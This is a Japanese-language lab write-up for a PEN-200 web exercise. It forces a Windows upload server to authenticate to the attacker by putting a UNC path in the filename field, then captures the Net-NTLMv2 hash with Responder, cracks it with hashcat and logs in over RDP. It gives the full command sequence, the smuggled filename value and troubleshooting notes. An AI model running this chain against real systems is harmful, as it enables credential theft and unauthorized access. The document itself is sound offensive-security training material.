# ファイルアップロード → UNC強制認証 → Net-NTLMv2奪取 → クラック → RDP

## 概要
- 対象: marketingwk01（Windowsホスト / Web: Go net/http サーバ, port 8000「Mountain Desserts」）
- テーマ: アップロード機能を「Webshell実行の場」ではなく「SMB強制認証のレバー」として使い、Net-NTLMv2を奪取
- 手法: Forced Authentication（MITRE T1187）＋ Responder
- ラボ: PEN-200 Web系アプリ攻撃 / Net-NTLMv2キャプチャ
- ※IPはラボインスタンスで変わる。以下 `<kali>` `<target>` で表記

## 発想の核心（一番の教訓）
- タスクが「**Net-NTLMv2を取得せよ**」と言っている時点で答えは半分出ている
- Net-NTLMv2 = ネットワーク越しのNTLM認証の産物 → **標的に、自分（Kali）へ認証させる**しかない
- upload は webshell を置いて実行する場所ではなく、**サーバにUNCパスを踏ませてSMB認証を誘発するレバー**
- Windowsは `\\IP\...` に触れると自動でNTLM認証しに行く → Responderで待ち受けて回収

## 列挙でのサイン
```bash
whatweb http://<target>:8000      # => Golang net/http server
gobuster dir -u http://<target>:8000 -w <wordlist>  # upload, test, aux, com1, nul ...
nmap -p- -sV <target>             # 135,139,445,3389,5985/5986(WinRM),8000,47001 ...
```
- `whatweb` が **Golang net/http server** → PHPハンドラ無し。`.php` はテキストでそのまま返る＝実行されない
- gobuster で `aux` `com1` `nul`（+`con`）が403 → **Windows予約デバイス名** = Windowsホストのフィンガープリント
- `.php` も `.exe` も上げて叩いても「置物」。静的配信サーバに実行エンジンは無い（= webshell路線は死に）

## 最終的に通った手順
```bash
# 0) /etc/hosts に登録
sudo sh -c 'echo "<target> marketingwk01" >> /etc/hosts'

# 1) Responder起動（eth0 or tun0。標的から到達できるIFを ip a で確認）
sudo responder -I eth0
#   -> Responder IP が UNC に入れるIP（例: 10.x.x.x）

# 2) Burpで upload をインターセプトし、filename を UNC に差し替えて送信
#    Content-Disposition: form-data; name="myFile"; filename="\\<kali>\share\test.txt"

# 3) ハッシュ回収（コンソール + ログ両方）
cat /usr/share/responder/logs/SMB-NTLMv2-SSP-<target>.txt
#   例: sam::MARKETINGWK01:1122334455667788:....

# 4) クラック（Net-NTLMv2 = モード5600）
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt

# 5) 接続（sam は非管理者だったので RDP で侵入）
xfreerdp /u:sam /p:'<cracked>' /v:<target> /cert:ignore +clipboard
```

## ハマりどころと学び
### 1. filename の UNC を URLエンコードしてはいけない
- CyberChef等で `\\10..\share` を `%5C%5C10..` にして送ると、サーバは **%5C をデコードせず文字列のまま保存** → UNCにならず不発（レスポンスは `Successfully Uploaded File: %5C%5C...`）
- **生のバックスラッシュ `\\<kali>\share\test.txt`** で送る。Raw/Hexで `5C 5C`（`25 35 43`=`%5C`ではない）を確認
- 生`\`で送るとレスポンスが変わる（例: `200 / Content-Length: 0` の空応答）。これは**サーバがUNCを実パスとして開きに行った**サイン＝踏めている合図

### 2. ブラウザは filename を自動で basename にする
- Proxyのhistoryで `\\..\test.txt` が `test.txt` に見えるのはブラウザが basename 化するから
- **Repeaterで送信バイトを完全固定**して送るのが確実（Proxyが根本的にダメなのではない）

### 3. Responder は同じハッシュをコンソールに1回しか出さない
- 「来ない」と思っても既に拾っている場合がある → **必ず `/usr/share/responder/logs/` を見る**
- 再送するなら filename をユニーク名に変える＋Responder再起動

### 4. Net-NTLMv2 はそのままログインできない（PtH不可）
- SAMから抜くNTハッシュ（PtH可）とは別物。Net-NTLMv2は**使い捨ての応答**
- 使い道は2択: **クラック（-m 5600）** か **リレー（ntlmrelayx）**
- LM:NTの前半が全部同じ（`aad3b435...`）なのはLMが無効化されてるから。現役はNT（後半）

### 5. 共有が「見える」≠「アクセスできる」
- `smbclient -L` で `ADMIN$ / C$ / IPC$` が一覧表示される → これは **IPC$経由で誰でも取れる**
- 実際に `C$` へ tree connect すると `NT_STATUS_ACCESS_DENIED` → **sam は非管理者**（管理共有は管理者のみ）
- 「ADMIN$/C$が見えた＝管理者」は誤り。アクセスして初めて分かる
- `ADMIN`（$なし）は `NT_STATUS_BAD_NETWORK_NAME`（共有名は `ADMIN$`）

### 6. 非管理者でも入れる経路を複数試す
- `evil-winrm` → `WinRMAuthorizationError`（認証は通るが Remote Management Users ではない）
- `psexec` → ADMIN$に書けず不可（非管理者）
- **RDP（3389）→ 成功**（sam は Remote Desktop Users だった）
- 事前確認: `nxc smb/winrm/rdp <target> -u sam -p '<pass>'` で (Pwn3d!)/可否を見る

### 7. フラグはダブルクリックせず type / cat
- ダブルクリックは拡張子の関連付け頼み。最小構成ラボでは関連付けが無くエラーになる
- `type C:\Users\sam\Desktop\local.txt`（or `Get-Content` / `cat`）なら関連付け不要で中身を直接読める

## 定石として覚えておく
- **「Net-NTLMv2を取れ」= Forced Authentication を疑う**
- 誘発ベクターは filename のUNC以外にも: SCFファイル, .url/.lnk, XXE, SSRF, 画像の外部参照など
- 入口が違っても「**Windowsに `\\自分IP\` を触らせて Responder / ntlmrelayx で回収**」はワンパターン
- 取得後は **クラック or リレー**

## 参考URL
https://attack.mitre.org/techniques/T1187/
https://gist.github.com/egre55/c058744a4240af6515eb32b2d33fbed3
